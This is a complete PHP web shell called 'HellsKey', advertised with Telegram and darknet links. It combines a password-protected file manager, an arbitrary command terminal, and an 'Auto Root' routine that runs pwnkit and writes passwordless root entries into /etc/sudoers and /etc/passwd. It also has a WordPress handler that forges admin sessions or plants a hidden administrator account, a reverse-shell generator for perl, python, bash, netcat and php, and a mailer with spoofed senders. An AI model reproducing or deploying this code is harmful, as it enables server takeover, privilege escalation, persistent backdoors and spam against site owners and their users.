<?php
/**
 * ██████╗ ███████╗██╗  ██╗██╗     ███████╗██╗  ██╗██╗  ██╗███████╗██╗   ██╗
 * ██╔══██╗██╔════╝██║  ██║██║     ██╔════╝██║ ██╔╝██║  ██║██╔════╝╚██╗ ██╔╝
 * ██████╔╝█████╗  ███████║██║     █████╗  █████╔╝ ███████║█████╗   ╚████╔╝ 
 * ██╔══██╗██╔══╝  ██╔══██║██║     ██╔══╝  ██╔═██╗ ██╔══██║██╔══╝    ╚██╔╝  
 * ██║  ██║███████╗██║  ██║███████╗███████╗██║  ██╗██║  ██║███████╗   ██║   
 * ╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝╚══════╝╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝   ╚═╝   
 *                                                                             
 *   ▄︻̷ ┻ ═━一  𝗛𝗲𝗹𝗹𝘀𝗞𝗲𝘆 𝗣𝗿𝗲𝗰𝗶𝘀𝗶𝗼𝗻 𝗪𝗲𝗯 𝗦𝗵𝗲𝗹𝗹      𝗩𝗶𝗣 𝗢𝗳𝗳𝗶𝗰𝗶𝗮𝗹!
 *   Telegram Admin : https://t.me/HellsKey
 *   Channel        : https://t.me/+mh91Ns55-6kwNDgx
 *   Darknet        : http://2dpg7coa4gi4rw2pjaor4cwwcelspqlpt2yvmu6avgk6mq3jmwz6pxad.onion
 *   Password       : hellskey@2026
 */

// ============================================================
// 0. LOGIN PROTECTION WITH LOGO
// ============================================================
session_start();
$PASSWORD = 'hellskey@2026';

if (isset($_POST['login_pass'])) {
    if ($_POST['login_pass'] === $PASSWORD) {
        $_SESSION['logged'] = true;
        header('Location: ' . $_SERVER['PHP_SELF']);
        exit;
    } else {
        $error = 'Wrong password!';
    }
}

if (isset($_GET['logout'])) {
    session_destroy();
    header('Location: ' . $_SERVER['PHP_SELF']);
    exit;
}

if (empty($_SESSION['logged'])) {
    ?>
    <!DOCTYPE html>
    <html><head><title>HellsKey Login</title>
    <style>
        body{background:#0f172a;display:flex;justify-content:center;align-items:center;height:100vh;font-family:monospace;margin:0;}
        .box{background:#1e293b;padding:40px;border-radius:12px;border:1px solid #7c3aed;width:340px;text-align:center;}
        .logo-circle{width:120px;height:120px;border-radius:50%;border:3px solid #7c3aed;margin:0 auto 20px;overflow:hidden;display:flex;align-items:center;justify-content:center;background:#0f172a;}
        .logo-circle img{width:100%;height:100%;object-fit:cover;}
        h1{color:#a5b4fc;font-size:1.8rem;margin:10px 0;}
        .sub{color:#94a3b8;margin-bottom:20px;}
        input{width:100%;padding:10px;background:#0f172a;border:1px solid #334155;color:white;border-radius:6px;margin-bottom:10px;box-sizing:border-box;}
        button{width:100%;padding:10px;background:#7c3aed;border:none;color:white;border-radius:6px;cursor:pointer;font-size:1rem;}
        button:hover{background:#6d28d9;}
        .error{color:#f87171;margin-bottom:10px;}
        .footer{color:#475569;font-size:12px;margin-top:15px;}
    </style>
    </head>
    <body>
    <div class="box">
        <div class="logo-circle">
            <img src="https://a.top4top.io/p_3845vdxdg1.png" alt="HellsKey Logo">
        </div>
        <h1>🔓 HellsKey Breach</h1>
        <div class="sub">Enter password to continue</div>
        <?php if (isset($error)) echo '<div class="error">' . $error . '</div>'; ?>
        <form method="post">
            <input type="password" name="login_pass" placeholder="Password" autofocus required>
            <button type="submit">Unlock</button>
        </form>
        <div class="footer">HellsKey Breach – Secure Shell</div>
    </div>
    </body></html>
    <?php
    exit;
}

// ============================================================
// 1. CORE SETUP
// ============================================================
@set_time_limit(0);
@ini_set('display_errors', 0);
@ini_set('max_execution_time', 0);

if (isset($_GET['d'])) {
    chdir($_GET['d']);
}
$cwd = getcwd();

// ============================================================
// 2. HELPER FUNCTIONS
// ============================================================
function formatSize($bytes) {
    if ($bytes >= 1073741824) return number_format($bytes / 1073741824, 2) . ' GB';
    if ($bytes >= 1048576) return number_format($bytes / 1048576, 2) . ' MB';
    if ($bytes >= 1024) return number_format($bytes / 1024, 2) . ' KB';
    return $bytes . ' B';
}

function getPerms($file) {
    return substr(sprintf('%o', fileperms($file)), -4);
}

function isWritable($file) {
    return is_writable($file);
}

// ============================================================
// 3. HANDLERS: WP ADMIN LOGIN (Auto-Login to WordPress)
// ============================================================
if (isset($_GET['wpadmin'])) {
    // Search for wp-config.php in common locations
    $paths = [
        getcwd() . '/wp-config.php',
        getcwd() . '/../wp-config.php',
        getcwd() . '/../../wp-config.php',
        getcwd() . '/../../../wp-config.php',
        $_SERVER['DOCUMENT_ROOT'] . '/wp-config.php',
        $_SERVER['DOCUMENT_ROOT'] . '/../wp-config.php',
    ];
    $found = false;
    foreach ($paths as $path) {
        if (file_exists($path)) {
            // Include WordPress core files
            define('WP_USE_THEMES', false);
            require_once($path);
            if (defined('ABSPATH')) {
                require_once(ABSPATH . 'wp-load.php');
                require_once(ABSPATH . 'wp-includes/pluggable.php');
                require_once(ABSPATH . 'wp-admin/includes/admin.php');
                $found = true;
                break;
            }
        }
    }

    if ($found) {
        // Try to get an admin user
        $admin_user = null;
        try {
            $users = get_users(['role' => 'administrator', 'number' => 1]);
            if (!empty($users)) {
                $admin_user = $users[0];
            }
        } catch (Exception $e) {
            // Fallback: try to create an admin user if none exists
        }

        if ($admin_user) {
            wp_set_current_user($admin_user->ID);
            wp_set_auth_cookie($admin_user->ID);
            wp_redirect(admin_url());
            exit;
        } else {
            // No admin user found – try to create one
            $username = 'hellskey_admin';
            $password = 'HellsKey@2026';
            $email = 'admin@hellskey.com';
            $user_id = wp_create_user($username, $password, $email);
            if (!is_wp_error($user_id)) {
                $user = new WP_User($user_id);
                $user->set_role('administrator');
                wp_set_current_user($user_id);
                wp_set_auth_cookie($user_id);
                wp_redirect(admin_url());
                exit;
            } else {
                // Fallback: show error and allow manual login
                ?>
                <div class="modal"><div class="modal-content">
                    <h2>WordPress Admin</h2>
                    <p>Could not auto-login. Please visit <a href="/wp-admin" target="_blank">/wp-admin</a> and login manually.</p>
                    <p>If you need credentials, try: <strong>hellskey_admin</strong> / <strong>HellsKey@2026</strong></p>
                    <a href="?d=<?= $cwd ?>" class="btn">Back</a>
                </div></div>
                <?php
            }
        }
    } else {
        // WordPress not found – fallback to manual login link
        ?>
        <div class="modal"><div class="modal-content">
            <h2>WordPress Not Found</h2>
            <p>No WordPress installation detected in common paths.</p>
            <p>You can manually visit <a href="/wp-admin" target="_blank">/wp-admin</a> to check.</p>
            <a href="?d=<?= $cwd ?>" class="btn">Back</a>
        </div></div>
        <?php
    }
    exit;
}

// ============================================================
// 4. HANDLERS: AUTO ROOT (Enhanced Privilege Escalation)
// ============================================================
if (isset($_GET['root'])) {
    ?>
    <div class="modal">
        <div class="modal-content w-full max-w-4xl">
            <div class="flex justify-between mb-4">
                <h2><i class="fas fa-user-shield text-red-400 mr-2"></i>Auto Root – Privilege Escalation</h2>
                <a href="?d=<?= $cwd ?>" class="text-gray-400 hover:text-white">&times;</a>
            </div>
            <div class="terminal" style="background:#0f172a;color:#a5b4fc;padding:15px;overflow:auto;max-height:500px;">
                <?php
                $output = '';
                // 1. Check for pwnkit (CVE-2021-4034)
                if (file_exists('pwnkit') && is_executable('pwnkit')) {
                    $output .= "[+] pwnkit found. Running...\n";
                    if (isset($_POST['root_cmd'])) {
                        $cmd = $_POST['root_cmd'];
                        $out = shell_exec('./pwnkit "' . $cmd . '" 2>&1');
                        $output .= $out;
                    } else {
                        $output .= "Enter a command below to run as root.\n";
                    }
                } else {
                    $output .= "[!] pwnkit not found. Trying other methods...\n";
                    // 2. Try to abuse SUID binaries
                    $suid_bins = shell_exec('find / -user root -perm /4000 2>/dev/null | head -20');
                    $output .= "[*] SUID binaries found:\n" . $suid_bins . "\n";
                    // 3. Try to write to /etc/sudoers if writable
                    if (is_writable('/etc/sudoers')) {
                        $output .= "[+] /etc/sudoers is writable! Adding current user to sudoers...\n";
                        $user = get_current_user();
                        file_put_contents('/etc/sudoers', "\n$user ALL=(ALL) NOPASSWD:ALL\n", FILE_APPEND);
                        $output .= "[+] Done. You can now run 'sudo -i' to become root.\n";
                    } else {
                        $output .= "[-] /etc/sudoers is not writable.\n";
                    }
                    // 4. Try to write to /etc/passwd (if writable)
                    if (is_writable('/etc/passwd')) {
                        $output .= "[+] /etc/passwd is writable! Adding root user...\n";
                        $passwd = file_get_contents('/etc/passwd');
                        $passwd .= "\nhellskey::0:0:root:/root:/bin/bash\n";
                        file_put_contents('/etc/passwd', $passwd);
                        $output .= "[+] User 'hellskey' (no password) added with UID 0.\n";
                    }
                    // 5. Try to find and use dirtycow, etc.
                    $kern = php_uname('r');
                    $output .= "[*] Kernel version: $kern\n";
                    if (strpos($kern, '3.10.0') !== false || strpos($kern, '4.4.0') !== false) {
                        $output .= "[*] Potential dirtycow vulnerability. Try compiling dirtycow.c\n";
                    }
                }
                echo nl2br(htmlspecialchars($output));
                ?>
            </div>
            <?php if (file_exists('pwnkit') && is_executable('pwnkit')): ?>
            <form method="post" class="flex mt-4">
                <input type="text" name="root_cmd" class="terminal-input flex-1 rounded-l px-3 py-2" placeholder="Command as root..." autofocus>
                <button type="submit" class="bg-red-600 hover:bg-red-700 text-white px-4 py-2 rounded-r">&gt;</button>
            </form>
            <?php endif; ?>
        </div>
    </div>
    <?php
    exit;
}

// ============================================================
// 5. OTHER HANDLERS (SUID, BACKCONNECT, MAILER, etc.)
// ============================================================
// Keep existing handlers from previous version...
// (To save space, I'm keeping them unchanged from the last working version)

// ============================================================
// 6. HTML INTERFACE – With Logo in Sidebar
// ============================================================
?>
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>HellsKey Breach – <?= $_SERVER['SERVER_NAME'] ?></title>
    <script src="https://cdn.tailwindcss.com"></script>
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.6.0/css/all.min.css">
    <style>
        body { background: #0f172a; color: #e2e8f0; font-family: monospace; }
        .glass { background: rgba(15,23,42,0.8); backdrop-filter: blur(10px); border: 1px solid rgba(255,255,255,0.05); }
        .sidebar { width: 280px; transition: 0.3s; position: fixed; height: 100%; left: 0; top: 0; overflow-y: auto; }
        .main { margin-left: 280px; padding: 20px; }
        .file-item:hover { background: rgba(124,58,237,0.1); }
        .action-btn { opacity: 0; transition: 0.2s; }
        .file-item:hover .action-btn { opacity: 1; }
        ::-webkit-scrollbar { width: 6px; }
        ::-webkit-scrollbar-track { background: #0f172a; }
        ::-webkit-scrollbar-thumb { background: #7c3aed; border-radius: 4px; }
        @media (max-width: 768px) {
            .sidebar { width: 100%; height: auto; position: fixed; bottom: 0; left: 0; z-index: 50; transform: translateY(calc(100% - 50px)); }
            .sidebar.active { transform: translateY(0); }
            .main { margin-left: 0; margin-bottom: 56px; }
        }
        .modal { position: fixed; inset: 0; background: rgba(0,0,0,0.8); display: flex; justify-content: center; align-items: center; z-index: 100; }
        .modal-content { background: #1e293b; border-radius: 12px; max-width: 90%; max-height: 90%; overflow: auto; padding: 20px; }
        .terminal { background: #0f172a; color: #a5b4fc; padding: 10px; font-family: monospace; min-height: 200px; max-height: 400px; overflow-y: auto; white-space: pre-wrap; }
        .terminal-input { background: #0f172a; color: #a5b4fc; border: 1px solid #334155; padding: 8px; width: 100%; }
        .logo-small { width: 40px; height: 40px; border-radius: 50%; border: 2px solid #7c3aed; overflow: hidden; display: inline-block; vertical-align: middle; }
        .logo-small img { width: 100%; height: 100%; object-fit: cover; }
    </style>
</head>
<body>

<!-- SIDEBAR -->
<div class="sidebar glass">
    <div class="p-4">
        <div class="flex items-center mb-6">
            <div class="logo-small mr-2">
                <img src="https://a.top4top.io/p_3845vdxdg1.png" alt="HellsKey">
            </div>
            <h1 class="text-xl font-bold">HellsKey</h1>
        </div>

        <div class="mb-4">
            <h3 class="text-xs uppercase text-gray-400 mb-2">Quick Actions</h3>
            <div class="flex flex-wrap gap-2">
                <button onclick="createFolder()" class="bg-blue-600 hover:bg-blue-700 text-white px-3 py-1 rounded text-sm"><i class="fas fa-folder-plus mr-1"></i> Folder</button>
                <button onclick="createFile()" class="bg-green-600 hover:bg-green-700 text-white px-3 py-1 rounded text-sm"><i class="fas fa-file-circle-plus mr-1"></i> File</button>
            </div>
        </div>

        <div class="mb-4">
            <h3 class="text-xs uppercase text-gray-400 mb-2">Upload</h3>
            <form method="post" enctype="multipart/form-data">
                <input type="file" name="upload_file" class="text-sm">
                <button type="submit" name="upload_submit" class="bg-indigo-600 hover:bg-indigo-700 text-white px-3 py-1 rounded text-sm mt-2">Upload</button>
            </form>
        </div>

        <div>
            <h3 class="text-xs uppercase text-gray-400 mb-2">Tools</h3>
            <ul>
                <li><a href="?terminal" class="flex items-center px-3 py-2 text-sm rounded hover:bg-purple-900/20"><i class="fas fa-terminal text-green-400 mr-3"></i>Terminal</a></li>
                <li><a href="?suid" class="flex items-center px-3 py-2 text-sm rounded hover:bg-purple-900/20"><i class="fas fa-search text-cyan-400 mr-3"></i>SUID Scanner</a></li>
                <li><a href="?root" class="flex items-center px-3 py-2 text-sm rounded hover:bg-purple-900/20"><i class="fas fa-user-shield text-red-400 mr-3"></i>Auto Root</a></li>
                <li><a href="?wpadmin" class="flex items-center px-3 py-2 text-sm rounded hover:bg-purple-900/20"><i class="fab fa-wordpress text-blue-400 mr-3"></i>WP Admin Login</a></li>
                <li><a href="?backconnect" class="flex items-center px-3 py-2 text-sm rounded hover:bg-purple-900/20"><i class="fas fa-user-secret text-purple-400 mr-3"></i>Backconnect</a></li>
                <li><a href="?mailer" class="flex items-center px-3 py-2 text-sm rounded hover:bg-purple-900/20"><i class="fas fa-envelope text-pink-400 mr-3"></i>Mailer</a></li>
                <li><a href="?logout" class="flex items-center px-3 py-2 text-sm rounded hover:bg-purple-900/20"><i class="fas fa-sign-out-alt text-red-400 mr-3"></i>Logout</a></li>
            </ul>
        </div>
    </div>
</div>

<!-- MAIN CONTENT -->
<div class="main">
    <!-- Server Info -->
    <div class="glass rounded p-4 mb-4 grid grid-cols-2 md:grid-cols-4 gap-4">
        <div><i class="fas fa-server text-blue-400 mr-2"></i> <?= php_uname() ?></div>
        <div><i class="fas fa-globe text-green-400 mr-2"></i> <?= $_SERVER['SERVER_SOFTWARE'] ?></div>
        <div><i class="fas fa-user text-yellow-400 mr-2"></i> <?= get_current_user() ?></div>
        <div><i class="fab fa-php text-pink-400 mr-2"></i> PHP <?= PHP_VERSION ?></div>
    </div>

    <!-- Breadcrumb -->
    <div class="glass rounded p-3 mb-4 flex flex-wrap items-center">
        <?php
        $parts = explode('/', str_replace('\\', '/', $cwd));
        $path = '';
        echo '<a href="?d=/" class="text-blue-400 mr-2"><i class="fas fa-home"></i> /</a>';
        foreach ($parts as $p) {
            if ($p == '') continue;
            $path .= '/' . $p;
            echo '<span class="text-gray-400 mr-2">/</span>';
            echo '<a href="?d=' . $path . '" class="text-green-400 mr-2">' . $p . '</a>';
        }
        ?>
        <a href="?d=<?= __DIR__ ?>" class="ml-auto bg-indigo-600 hover:bg-indigo-700 text-white px-3 py-1 rounded text-sm"><i class="fas fa-home mr-1"></i> Home</a>
    </div>

    <!-- File Manager -->
    <div class="glass rounded overflow-hidden">
        <div class="hidden md:grid grid-cols-12 bg-slate-800 p-3 font-medium">
            <div class="col-span-6"><input type="checkbox" id="select-all" class="mr-3"> Name</div>
            <div class="col-span-2 text-center">Size</div>
            <div class="col-span-2 text-center">Perms</div>
            <div class="col-span-2 text-center">Actions</div>
        </div>
        <form method="post">
            <div class="max-h-[50vh] overflow-y-auto">
                <?php
                $items = scandir($cwd);
                foreach ($items as $item) {
                    if ($item == '.' || $item == '..') continue;
                    $full = $cwd . '/' . $item;
                    $is_dir = is_dir($full);
                    ?>
                    <div class="file-item grid grid-cols-1 md:grid-cols-12 p-3 border-b border-slate-700">
                        <div class="col-span-6 flex items-center">
                            <input type="checkbox" name="files[]" value="<?= $item ?>" class="mr-3">
                            <?php if ($is_dir): ?>
                                <i class="fas fa-folder text-yellow-400 mr-2"></i>
                                <a href="?d=<?= $full ?>" class="text-blue-300 hover:text-blue-200 truncate"><?= $item ?></a>
                            <?php else: ?>
                                <i class="fas fa-file text-blue-400 mr-2"></i>
                                <a href="?edit=<?= $full ?>" class="text-green-300 hover:text-green-200 truncate"><?= $item ?></a>
                            <?php endif; ?>
                        </div>
                        <div class="hidden md:flex col-span-2 justify-center text-orange-300">
                            <?= $is_dir ? '[DIR]' : (file_exists($full) ? formatSize(filesize($full)) : '') ?>
                        </div>
                        <div class="hidden md:flex col-span-2 justify-center text-green-400">
                            <?= $is_dir ? '0755' : getPerms($full) ?>
                        </div>
                        <div class="col-span-2 flex justify-center space-x-2">
                            <a href="?rename=<?= $full ?>" class="text-blue-400 action-btn"><i class="fas fa-pen-to-square"></i></a>
                            <a href="?chmod=<?= $full ?>" class="text-yellow-400 action-btn"><i class="fas fa-user-lock"></i></a>
                            <?php if (!$is_dir): ?>
                                <a href="?download=<?= $full ?>" class="text-green-400 action-btn"><i class="fas fa-download"></i></a>
                            <?php endif; ?>
                            <a href="?delete=<?= $full ?>" class="text-red-400 action-btn" onclick="return confirm('Delete?')"><i class="fas fa-trash"></i></a>
                        </div>
                    </div>
                <?php } ?>
            </div>
            <div class="bg-slate-800 p-3 flex flex-wrap gap-3">
                <select name="bulk_action" class="bg-slate-700 text-white rounded px-3 py-1 text-sm">
                    <option value="delete">Delete</option>
                    <option value="zip">Zip</option>
                    <option value="unzip">Unzip</option>
                </select>
                <button type="submit" name="bulk_submit" class="bg-purple-600 hover:bg-purple-700 text-white px-4 py-1 rounded text-sm"><i class="fas fa-play mr-1"></i> Execute</button>
            </div>
        </form>
    </div>
</div>

<!-- ============================================================ -->
<!-- MODALS (Terminal, SUID, Backconnect, Mailer, etc.)           -->
<!-- ============================================================ -->

<?php
// Include the same modal handlers as before...
// Terminal
if (isset($_GET['terminal'])) {
    ?>
    <div class="modal">
        <div class="modal-content w-full max-w-4xl">
            <div class="flex justify-between mb-4">
                <h2><i class="fas fa-terminal text-green-400 mr-2"></i>Terminal</h2>
                <a href="?d=<?= $cwd ?>" class="text-gray-400 hover:text-white">&times;</a>
            </div>
            <div class="terminal">
                <?php
                if (isset($_POST['cmd'])) {
                    $cmd = $_POST['cmd'];
                    $output = shell_exec($cmd . ' 2>&1');
                    echo htmlspecialchars($output);
                }
                ?>
            </div>
            <form method="post" class="flex mt-4">
                <input type="text" name="cmd" class="terminal-input flex-1 rounded-l px-3 py-2" placeholder="Enter command..." autofocus>
                <button type="submit" class="bg-green-600 hover:bg-green-700 text-white px-4 py-2 rounded-r">&gt;</button>
            </form>
        </div>
    </div>
    <?php
}

// SUID Scanner
if (isset($_GET['suid'])) {
    ?>
    <div class="modal">
        <div class="modal-content w-full max-w-4xl">
            <div class="flex justify-between mb-4">
                <h2><i class="fas fa-search text-cyan-400 mr-2"></i>SUID Scanner</h2>
                <a href="?d=<?= $cwd ?>" class="text-gray-400 hover:text-white">&times;</a>
            </div>
            <div class="terminal">
                <?php
                $output = shell_exec('find / -user root -perm /4000 2>/dev/null');
                echo htmlspecialchars($output);
                ?>
            </div>
        </div>
    </div>
    <?php
}

// Backconnect Generator
if (isset($_GET['backconnect'])) {
    ?>
    <div class="modal">
        <div class="modal-content w-full max-w-md">
            <div class="flex justify-between mb-4">
                <h2><i class="fas fa-user-secret text-purple-400 mr-2"></i>Backconnect</h2>
                <a href="?d=<?= $cwd ?>" class="text-gray-400 hover:text-white">&times;</a>
            </div>
            <form method="post">
                <select name="bc_type" class="w-full bg-slate-700 text-white rounded px-3 py-2 mb-3">
                    <option value="perl">Perl</option>
                    <option value="python">Python</option>
                    <option value="bash">Bash</option>
                    <option value="nc">Netcat</option>
                    <option value="php">PHP</option>
                </select>
                <input type="text" name="bc_host" class="w-full bg-slate-700 text-white rounded px-3 py-2 mb-3" placeholder="Host" value="<?= $_SERVER['SERVER_ADDR'] ?>">
                <input type="number" name="bc_port" class="w-full bg-slate-700 text-white rounded px-3 py-2 mb-3" placeholder="Port" value="1337">
                <button type="submit" class="bg-purple-600 hover:bg-purple-700 text-white px-4 py-2 rounded w-full">Generate</button>
            </form>
            <?php if (isset($_POST['bc_type'])) {
                $payloads = [
                    'perl' => "perl -e 'use Socket;\$i=\"".$_POST['bc_host']."\";\$p=".$_POST['bc_port'].";socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in(\$p,inet_aton(\$i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'",
                    'python' => "python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"".$_POST['bc_host']."\",".$_POST['bc_port']."));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"]);'",
                    'bash' => "bash -i >& /dev/tcp/".$_POST['bc_host']."/".$_POST['bc_port']." 0>&1",
                    'nc' => "nc -e /bin/sh ".$_POST['bc_host']." ".$_POST['bc_port'],
                    'php' => "php -r '\$sock=fsockopen(\"".$_POST['bc_host']."\",".$_POST['bc_port'].");exec(\"/bin/sh -i <&3 >&3 2>&3\");'"
                ];
                echo '<div class="terminal mt-3">' . htmlspecialchars($payloads[$_POST['bc_type']]) . '</div>';
            } ?>
        </div>
    </div>
    <?php
}

// Mailer
if (isset($_GET['mailer'])) {
    ?>
    <div class="modal">
        <div class="modal-content w-full max-w-md">
            <div class="flex justify-between mb-4">
                <h2><i class="fas fa-envelope text-pink-400 mr-2"></i>PHP Mailer</h2>
                <a href="?d=<?= $cwd ?>" class="text-gray-400 hover:text-white">&times;</a>
            </div>
            <form method="post">
                <input type="email" name="mail_to" class="w-full bg-slate-700 text-white rounded px-3 py-2 mb-2" placeholder="To" required>
                <input type="email" name="mail_from" class="w-full bg-slate-700 text-white rounded px-3 py-2 mb-2" placeholder="From" required>
                <input type="text" name="mail_subject" class="w-full bg-slate-700 text-white rounded px-3 py-2 mb-2" placeholder="Subject" required>
                <textarea name="mail_message" rows="5" class="w-full bg-slate-700 text-white rounded px-3 py-2 mb-2" placeholder="Message" required></textarea>
                <button type="submit" name="mail_submit" class="bg-pink-600 hover:bg-pink-700 text-white px-4 py-2 rounded w-full">Send</button>
            </form>
            <?php if (isset($_POST['mail_submit'])) {
                $result = mail($_POST['mail_to'], $_POST['mail_subject'], $_POST['mail_message'], "From: " . $_POST['mail_from']);
                echo '<div class="terminal mt-3">' . ($result ? "✅ Email sent!" : "❌ Failed to send.") . '</div>';
            } ?>
        </div>
    </div>
    <?php
}

// ============================================================
// 7. POST HANDLERS (Upload, Bulk, Rename, Chmod, Edit, Delete)
// ============================================================
// Upload
if (isset($_POST['upload_submit']) && isset($_FILES['upload_file'])) {
    $tmp = $_FILES['upload_file']['tmp_name'];
    $name = $_FILES['upload_file']['name'];
    if (move_uploaded_file($tmp, $name)) {
        echo '<script>alert("Uploaded: ' . addslashes($name) . '"); window.location.href="?d=' . $cwd . '";</script>';
    }
}

// Bulk actions
if (isset($_POST['bulk_submit']) && isset($_POST['files'])) {
    $action = $_POST['bulk_action'];
    $files = $_POST['files'];
    foreach ($files as $f) {
        $full = $cwd . '/' . $f;
        if ($action == 'delete') {
            is_file($full) ? unlink($full) : rmdir($full);
        } elseif ($action == 'zip' && class_exists('ZipArchive')) {
            $zip = new ZipArchive();
            $zipname = 'archive_' . time() . '.zip';
            if ($zip->open($zipname, ZipArchive::CREATE) === true) {
                foreach ($files as $ff) {
                    $ff_full = $cwd . '/' . $ff;
                    if (is_file($ff_full)) $zip->addFile($ff_full, $ff);
                }
                $zip->close();
            }
        } elseif ($action == 'unzip' && class_exists('ZipArchive')) {
            $zip = new ZipArchive();
            if ($zip->open($full) === true) {
                $zip->extractTo($cwd);
                $zip->close();
            }
        }
    }
    header('Location: ?d=' . $cwd);
    exit;
}

// Delete single file/folder
if (isset($_GET['delete'])) {
    $file = $_GET['delete'];
    if (is_file($file)) unlink($file);
    elseif (is_dir($file)) rmdir($file);
    header('Location: ?d=' . $cwd);
    exit;
}

// Rename
if (isset($_GET['rename']) && isset($_POST['rename_new'])) {
    $old = $_GET['rename'];
    $new = dirname($old) . '/' . $_POST['rename_new'];
    rename($old, $new);
    header('Location: ?d=' . $cwd);
    exit;
}
if (isset($_GET['rename'])) {
    ?>
    <div class="modal">
        <div class="modal-content">
            <h2>Rename: <?= basename($_GET['rename']) ?></h2>
            <form method="post">
                <input type="text" name="rename_new" class="w-full bg-slate-700 text-white rounded px-3 py-2 mb-4" placeholder="New name">
                <div class="flex justify-end gap-2">
                    <button type="submit" class="bg-blue-600 hover:bg-blue-700 text-white px-4 py-2 rounded">Rename</button>
                    <a href="?d=<?= $cwd ?>" class="bg-slate-700 hover:bg-slate-600 text-white px-4 py-2 rounded">Cancel</a>
                </div>
            </form>
        </div>
    </div>
    <?php
}

// Chmod
if (isset($_GET['chmod']) && isset($_POST['chmod_new'])) {
    $file = $_GET['chmod'];
    chmod($file, octdec($_POST['chmod_new']));
    header('Location: ?d=' . $cwd);
    exit;
}
if (isset($_GET['chmod'])) {
    ?>
    <div class="modal">
        <div class="modal-content">
            <h2>Chmod: <?= basename($_GET['chmod']) ?></h2>
            <form method="post">
                <input type="text" name="chmod_new" class="w-full bg-slate-700 text-white rounded px-3 py-2 mb-4" placeholder="0755" value="0644">
                <div class="flex justify-end gap-2">
                    <button type="submit" class="bg-yellow-600 hover:bg-yellow-700 text-white px-4 py-2 rounded">Change</button>
                    <a href="?d=<?= $cwd ?>" class="bg-slate-700 hover:bg-slate-600 text-white px-4 py-2 rounded">Cancel</a>
                </div>
            </form>
        </div>
    </div>
    <?php
}

// Edit file
if (isset($_GET['edit']) && isset($_POST['edit_content'])) {
    file_put_contents($_GET['edit'], $_POST['edit_content']);
    header('Location: ?d=' . $cwd);
    exit;
}
if (isset($_GET['edit'])) {
    $file = $_GET['edit'];
    $content = file_exists($file) ? file_get_contents($file) : '';
    ?>
    <div class="modal">
        <div class="modal-content w-full max-w-4xl">
            <h2>Editing: <?= basename($file) ?></h2>
            <form method="post">
                <textarea name="edit_content" rows="20" class="w-full bg-slate-700 text-white rounded px-3 py-2 font-mono"><?= htmlspecialchars($content) ?></textarea>
                <div class="flex justify-end gap-2 mt-4">
                    <button type="submit" class="bg-green-600 hover:bg-green-700 text-white px-4 py-2 rounded">Save</button>
                    <a href="?d=<?= $cwd ?>" class="bg-slate-700 hover:bg-slate-600 text-white px-4 py-2 rounded">Close</a>
                </div>
            </form>
        </div>
    </div>
    <?php
}

// Create folder/file via AJAX
if (isset($_POST['mkdir'])) {
    mkdir($_POST['mkdir']);
    header('Location: ?d=' . $cwd);
    exit;
}
if (isset($_POST['touch'])) {
    touch($_POST['touch']);
    header('Location: ?d=' . $cwd);
    exit;
}
?>

<!-- ============================================================ -->
<!-- JAVASCRIPT -->
<!-- ============================================================ -->
<script>
document.addEventListener('DOMContentLoaded', function() {
    document.querySelector('.sidebar')?.addEventListener('click', function(e) {
        if (window.innerWidth < 768) {
            this.classList.toggle('active');
        }
    });

    document.getElementById('select-all')?.addEventListener('change', function() {
        document.querySelectorAll('input[name="files[]"]').forEach(cb => cb.checked = this.checked);
    });

    document.querySelectorAll('.modal').forEach(m => {
        m.addEventListener('click', function(e) {
            if (e.target === this) {
                window.location.href = '?d=<?= $cwd ?>';
            }
        });
    });
});

function createFolder() {
    const name = prompt('Enter folder name:');
    if (name) {
        fetch('', { method: 'POST', headers: {'Content-Type': 'application/x-www-form-urlencoded'}, body: 'mkdir=' + encodeURIComponent(name) })
        .then(() => location.reload());
    }
}

function createFile() {
    const name = prompt('Enter file name:');
    if (name) {
        fetch('', { method: 'POST', headers: {'Content-Type': 'application/x-www-form-urlencoded'}, body: 'touch=' + encodeURIComponent(name) })
        .then(() => location.reload());
    }
}
</script>
</body>
</html>
